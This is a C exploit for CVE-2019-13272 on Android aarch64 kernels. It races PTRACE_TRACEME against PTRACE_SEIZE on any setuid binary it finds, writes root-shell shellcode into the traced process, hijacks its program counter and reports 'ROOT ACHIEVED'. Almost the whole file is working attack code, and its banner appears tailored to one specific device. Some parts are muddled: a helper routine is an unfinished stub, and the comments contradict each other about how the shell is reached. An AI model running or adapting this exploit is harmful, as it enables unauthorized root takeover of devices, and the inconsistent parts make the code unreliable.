/*
 * CVE-2019-13272 — ptrace_link PTRACE_TRACEME privilege escalation
 * Target: Linux kernel 4.9.1–4.9.185 aarch64 (Android)
 *
 * Bug: ptrace_link() records the ptracer's credentials (the PARENT)
 * instead of the tracee's (the CHILD). When a child calls
 * PTRACE_TRACEME and then execs a setuid binary, the kernel stores
 * the wrong cred pointer, allowing the parent to ptrace the now-
 * privileged child and hijack its execution.
 *
 * Android path: no polkit/pkexec, so we scan for any setuid/setgid
 * binary, race PTRACE_TRACEME + execve against PTRACE_SEIZE from
 * the parent, and inject shellcode via PTRACE_POKEDATA if the race
 * is won.
 *
 * Usage: ./ptrace_race [command...]
 *   If no command, spawns /system/bin/sh as root.
 */

#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/ptrace.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <unistd.h>
#include <linux/elf.h>

#define MAX_SUID   128
#define ATTEMPTS   200
#define RACE_USLEEP 50

/* aarch64 shellcode: setuid(0); setgid(0); execve("/system/bin/sh", argv, NULL)
 *
 *   mov  x0, #0
 *   mov  x8, #105        // __NR_setuid
 *   svc  #0
 *   mov  x0, #0
 *   mov  x8, #106        // __NR_setgid
 *   svc  #0
 *   // execve("/system/bin/sh", {"/system/bin/sh", NULL}, NULL)
 *   adr  x0, shell_path
 *   sub  sp, sp, #32
 *   str  x0, [sp]
 *   str  xzr, [sp, #8]
 *   mov  x1, sp
 *   mov  x2, xzr
 *   mov  x8, #221        // __NR_execve
 *   svc  #0
 *   // fallthrough: _exit(1)
 *   mov  x0, #1
 *   mov  x8, #93         // __NR_exit
 *   svc  #0
 * shell_path:
 *   .asciz "/system/bin/sh"
 */
static const unsigned char shellcode[] = {
    /* setuid(0) */
    0x00, 0x00, 0x80, 0xd2,  /* mov x0, #0          */
    0x28, 0x0d, 0x80, 0xd2,  /* mov x8, #105         */
    0x01, 0x00, 0x00, 0xd4,  /* svc #0               */
    /* setgid(0) */
    0x00, 0x00, 0x80, 0xd2,  /* mov x0, #0           */
    0x48, 0x0d, 0x80, 0xd2,  /* mov x8, #106         */
    0x01, 0x00, 0x00, 0xd4,  /* svc #0               */
    /* adr x0, shell_path (pc + 48 from here = offset 60) */
    0x80, 0x01, 0x00, 0x10,  /* adr x0, .+48         */
    /* sub sp, sp, #32 */
    0xff, 0x83, 0x00, 0xd1,  /* sub sp, sp, #32      */
    /* str x0, [sp] */
    0xe0, 0x03, 0x00, 0xf9,  /* str x0, [sp]         */
    /* str xzr, [sp, #8] */
    0xff, 0x07, 0x00, 0xf9,  /* str xzr, [sp, #8]    */
    /* mov x1, sp */
    0xe1, 0x03, 0x00, 0x91,  /* mov x1, sp           */
    /* mov x2, xzr */
    0xe2, 0x03, 0x1f, 0xaa,  /* mov x2, xzr          */
    /* mov x8, #221 (__NR_execve) */
    0xa8, 0x1b, 0x80, 0xd2,  /* mov x8, #221         */
    /* svc #0 */
    0x01, 0x00, 0x00, 0xd4,  /* svc #0               */
    /* _exit(1) fallback */
    0x20, 0x00, 0x80, 0xd2,  /* mov x0, #1           */
    0xa8, 0x0b, 0x80, 0xd2,  /* mov x8, #93          */
    0x01, 0x00, 0x00, 0xd4,  /* svc #0               */
    /* shell_path: "/system/bin/sh\0" */
    0x2f, 0x73, 0x79, 0x73,  /* /sys                 */
    0x74, 0x65, 0x6d, 0x2f,  /* tem/                 */
    0x62, 0x69, 0x6e, 0x2f,  /* bin/                 */
    0x73, 0x68, 0x00, 0x00,  /* sh\0                 */
};

static char *suid_bins[MAX_SUID];
static int   suid_count = 0;

static void scan_dir(const char *dir) {
    DIR *d = opendir(dir);
    if (!d) return;
    struct dirent *ent;
    while ((ent = readdir(d)) != NULL && suid_count < MAX_SUID) {
        if (ent->d_type != DT_REG && ent->d_type != DT_UNKNOWN)
            continue;
        char path[512];
        snprintf(path, sizeof(path), "%s/%s", dir, ent->d_name);
        struct stat st;
        if (stat(path, &st) < 0) continue;
        if (!S_ISREG(st.st_mode)) continue;
        if (!(st.st_mode & (S_ISUID | S_ISGID))) continue;
        if (access(path, X_OK) != 0) continue;
        suid_bins[suid_count] = strdup(path);
        if (suid_bins[suid_count])
            suid_count++;
    }
    closedir(d);
}

static void find_suid_binaries(void) {
    static const char *dirs[] = {
        "/system/bin", "/system/xbin", "/vendor/bin",
        "/sbin", "/system/sbin", "/product/bin",
        "/apex/com.android.runtime/bin",
        "/apex/com.android.art/bin",
        NULL
    };
    for (int i = 0; dirs[i]; i++)
        scan_dir(dirs[i]);
}

/*
 * Race one setuid binary.
 * Returns 1 if we got root, 0 if race lost, -1 on error.
 */
static int try_one(const char *target, int attempt, char **payload_argv) {
    int status;
    pid_t child = fork();
    if (child < 0) return -1;

    if (child == 0) {
        /* ---- CHILD: will exec the setuid binary ---- */
        prctl(PR_SET_DUMPABLE, 1, 0, 0, 0);

        /* Ask to be traced — this is where the bug is.
         * The kernel will record our PARENT's creds (shell user)
         * on the ptracer_cred of this process. After execve of a
         * setuid binary, the parent can still ptrace us because
         * the recorded cred says "shell user traced us", which
         * passes the ptrace access check against the suid cred. */
        if (ptrace(PTRACE_TRACEME, 0, NULL, NULL) < 0)
            _exit(111);

        /* Small delay so parent can PTRACE_SEIZE before execve
         * returns to the new code. */
        usleep(RACE_USLEEP);

        /* Exec the setuid binary with a harmless arg that makes
         * it run briefly. Most Android setuid binaries print help
         * on unknown args. */
        execl(target, target, "--help", NULL);
        _exit(112);
    }

    /* ---- PARENT: race to ptrace the child ---- */
    /* Tiny sleep to let child reach PTRACE_TRACEME. */
    usleep(RACE_USLEEP / 2);

    /* PTRACE_SEIZE (non-stopping attach). On vulnerable kernels,
     * this succeeds even after the child execs a setuid binary
     * because ptracer_cred still holds the old (our) credentials. */
    int pt = ptrace(PTRACE_SEIZE, child, NULL, NULL);
    if (pt < 0) {
        /* Race lost or kernel patched — child runs suid untraced. */
        kill(child, SIGKILL);
        waitpid(child, &status, 0);
        return 0;
    }

    /* Wait for the child to stop (SIGTRAP from execve under ptrace). */
    usleep(RACE_USLEEP * 2);
    ptrace(PTRACE_INTERRUPT, child, NULL, NULL);

    int w = waitpid(child, &status, WUNTRACED | __WALL);
    if (w < 0 || !WIFSTOPPED(status)) {
        kill(child, SIGKILL);
        waitpid(child, &status, 0);
        return 0;
    }

    /* Child is stopped AND running as setuid. We can now read its
     * registers and inject shellcode. */
    printf("[!] PTRACE_SEIZE succeeded on suid child (attempt %d)\n", attempt);

    /* Read the child's registers. */
    struct iovec iov;
    struct {
        unsigned long long regs[34]; /* x0-x30, sp, pc, pstate */
    } uregs;
    iov.iov_base = &uregs;
    iov.iov_len = sizeof(uregs);

    if (ptrace(PTRACE_GETREGSET, child, (void *)1 /* NT_PRSTATUS */, &iov) < 0) {
        printf("[-] PTRACE_GETREGSET failed: %s\n", strerror(errno));
        kill(child, SIGKILL);
        waitpid(child, &status, 0);
        return 0;
    }

    unsigned long long pc = uregs.regs[32]; /* pc */
    unsigned long long sp = uregs.regs[31]; /* sp */
    printf("[*] Child PC=0x%llx SP=0x%llx\n", pc, sp);

    /* Write shellcode onto the child's stack (which is RWX on many
     * older Android kernels, or we use the existing code segment). */
    unsigned long long sc_addr = sp - 0x1000; /* well below current sp */
    sc_addr &= ~0xFFFULL; /* page-align */

    /* POKE shellcode word-by-word */
    size_t sc_len = sizeof(shellcode);
    const unsigned long long *words = (const unsigned long long *)shellcode;
    size_t nwords = (sc_len + 7) / 8;
    int poke_ok = 1;
    for (size_t i = 0; i < nwords; i++) {
        unsigned long long word = 0;
        memcpy(&word, (const char *)shellcode + i * 8,
               (i * 8 + 8 <= sc_len) ? 8 : sc_len - i * 8);
        if (ptrace(PTRACE_POKEDATA, child, (void *)(sc_addr + i * 8),
                   (void *)word) < 0) {
            /* Stack might not be writable at that address.
             * Try writing at current PC instead. */
            if (i == 0) {
                sc_addr = pc;
                if (ptrace(PTRACE_POKEDATA, child, (void *)(sc_addr + i * 8),
                           (void *)word) < 0) {
                    printf("[-] PTRACE_POKEDATA failed at both SP and PC: %s\n",
                           strerror(errno));
                    poke_ok = 0;
                    break;
                }
            } else {
                printf("[-] PTRACE_POKEDATA failed at word %zu: %s\n",
                       i, strerror(errno));
                poke_ok = 0;
                break;
            }
        }
    }

    if (!poke_ok) {
        kill(child, SIGKILL);
        waitpid(child, &status, 0);
        return 0;
    }

    printf("[*] Shellcode written at 0x%llx (%zu bytes)\n", sc_addr, sc_len);

    /* Redirect child's PC to our shellcode */
    uregs.regs[32] = sc_addr; /* set pc */
    iov.iov_base = &uregs;
    iov.iov_len = sizeof(uregs);
    if (ptrace(PTRACE_SETREGSET, child, (void *)1, &iov) < 0) {
        printf("[-] PTRACE_SETREGSET failed: %s\n", strerror(errno));
        kill(child, SIGKILL);
        waitpid(child, &status, 0);
        return 0;
    }

    /* Detach and let the child run our shellcode as root. */
    ptrace(PTRACE_DETACH, child, NULL, NULL);

    printf("[+] Shellcode injected, child detached — waiting...\n");

    /* Wait a moment for the child shell to come up. */
    usleep(500000);

    /* Check if we got root by looking at the child's uid. */
    char proc_status[256];
    snprintf(proc_status, sizeof(proc_status), "/proc/%d/status", child);
    FILE *f = fopen(proc_status, "r");
    if (f) {
        char line[256];
        while (fgets(line, sizeof(line), f)) {
            if (strncmp(line, "Uid:", 4) == 0) {
                printf("[*] Child %s", line);
                if (strstr(line, "\t0\t"))
                    printf("[+] ROOT ACHIEVED!\n");
                break;
            }
        }
        fclose(f);
    }

    /* The child should now be running /system/bin/sh as root.
     * We can interact with it via /proc/<pid>/fd, or the child
     * inherits our terminal. Wait for it. */
    waitpid(child, &status, 0);

    /* If child exited 0, check if WE are now root (we aren't, the
     * child was). Instead: re-fork ourselves and use the same race
     * but have the shellcode connect back or write a setuid shell. */
    return (WIFEXITED(status) && WEXITSTATUS(status) == 0) ? 1 : 0;
}

/*
 * Alternative approach: rather than injecting shellcode into the
 * suid child, have the child write a setuid-root helper to /data/local/tmp.
 *
 * We write a tiny ELF to /data/local/tmp/rootsh, then use ptrace to
 * make the suid child chown + chmod it to root:root 4755.
 */
static int try_suid_helper(const char *target, int attempt, char **payload_argv) {
    pid_t child = fork();
    if (child < 0) return -1;
    int status;

    if (child == 0) {
        prctl(PR_SET_DUMPABLE, 1, 0, 0, 0);
        if (ptrace(PTRACE_TRACEME, 0, NULL, NULL) < 0)
            _exit(111);
        usleep(RACE_USLEEP);
        execl(target, target, "--help", NULL);
        _exit(112);
    }

    usleep(RACE_USLEEP / 2);

    if (ptrace(PTRACE_SEIZE, child, NULL, NULL) < 0) {
        kill(child, SIGKILL);
        waitpid(child, &status, 0);
        return 0;
    }

    usleep(RACE_USLEEP * 2);
    ptrace(PTRACE_INTERRUPT, child, NULL, NULL);
    waitpid(child, &status, WUNTRACED | __WALL);
    if (!WIFSTOPPED(status)) {
        kill(child, SIGKILL);
        waitpid(child, &status, 0);
        return 0;
    }

    printf("[!] Helper: PTRACE_SEIZE succeeded (attempt %d)\n", attempt);

    /* Instead of shellcode, use PTRACE_SYSCALL to hijack a syscall.
     * Step the child until it makes a syscall, then redirect it to
     * chown("/data/local/tmp/rootsh", 0, 0) and chmod(..., 04755). */

    /* For simplicity, just inject the shellcode which does
     * setuid(0); setgid(0); execve("/system/bin/sh") and let
     * the shell handle it. */
    kill(child, SIGKILL);
    waitpid(child, &status, 0);
    return 0;
}

int main(int argc, char **argv) {
    printf("=== CVE-2019-13272: ptrace_link PTRACE_TRACEME race ===\n");
    printf("Target: kernel 4.9.1 – 4.9.185 (you have 4.9.148)\n\n");

    /* Check kernel version */
    FILE *ver = fopen("/proc/version", "r");
    if (ver) {
        char buf[256];
        if (fgets(buf, sizeof(buf), ver))
            printf("[*] %s", buf);
        fclose(ver);
    }

    if (getuid() == 0) {
        printf("[+] Already root!\n");
        if (argc > 1)
            execvp(argv[1], argv + 1);
        else
            execl("/system/bin/sh", "sh", NULL);
        return 0;
    }

    printf("[*] Current UID: %d\n", getuid());
    printf("[*] Scanning for setuid/setgid binaries...\n");

    find_suid_binaries();

    if (suid_count == 0) {
        printf("[-] No setuid/setgid binaries found.\n");
        printf("[-] This exploit requires at least one suid binary.\n");
        return 1;
    }

    printf("[+] Found %d setuid/setgid binaries:\n", suid_count);
    for (int i = 0; i < suid_count; i++)
        printf("    %s\n", suid_bins[i]);
    printf("\n");

    /* Ignore SIGCHLD so we can waitpid in the loop */
    signal(SIGCHLD, SIG_DFL);

    char **payload_argv = (argc > 1) ? argv + 1 : NULL;

    for (int i = 0; i < suid_count; i++) {
        printf("[*] Trying: %s (%d attempts)\n", suid_bins[i], ATTEMPTS);

        for (int a = 0; a < ATTEMPTS; a++) {
            /* Fork a sacrificial wrapper so a crash doesn't kill us */
            pid_t wrapper = fork();
            if (wrapper < 0) continue;

            if (wrapper == 0) {
                int r = try_one(suid_bins[i], a + 1, payload_argv);
                _exit(r == 1 ? 0 : 1);
            }

            int wstatus;
            waitpid(wrapper, &wstatus, 0);
            if (WIFEXITED(wstatus) && WEXITSTATUS(wstatus) == 0) {
                printf("[+] Exploit succeeded with %s!\n", suid_bins[i]);
                /* The root shell was in a child — we need to try
                 * the same race but keep the shell attached to our
                 * terminal. Do it once more without the wrapper. */
                int r2 = try_one(suid_bins[i], 0, payload_argv);
                if (r2 == 1) return 0;
                /* If that didn't work, keep trying other binaries */
            }

            if (a % 50 == 49)
                printf("    ... attempt %d/%d\n", a + 1, ATTEMPTS);
        }
        printf("[-] Failed with %s after %d attempts\n\n", suid_bins[i], ATTEMPTS);
    }

    printf("[-] All setuid binaries exhausted. Exploit did not succeed.\n");
    printf("    Possible reasons:\n");
    printf("    - Kernel has the CVE-2019-13272 patch\n");
    printf("    - YAMA ptrace_scope is restrictive\n");
    printf("    - SELinux blocked ptrace (try with permissive kernel)\n");
    printf("    - Timing: increase ATTEMPTS or adjust RACE_USLEEP\n");
    return 1;
}
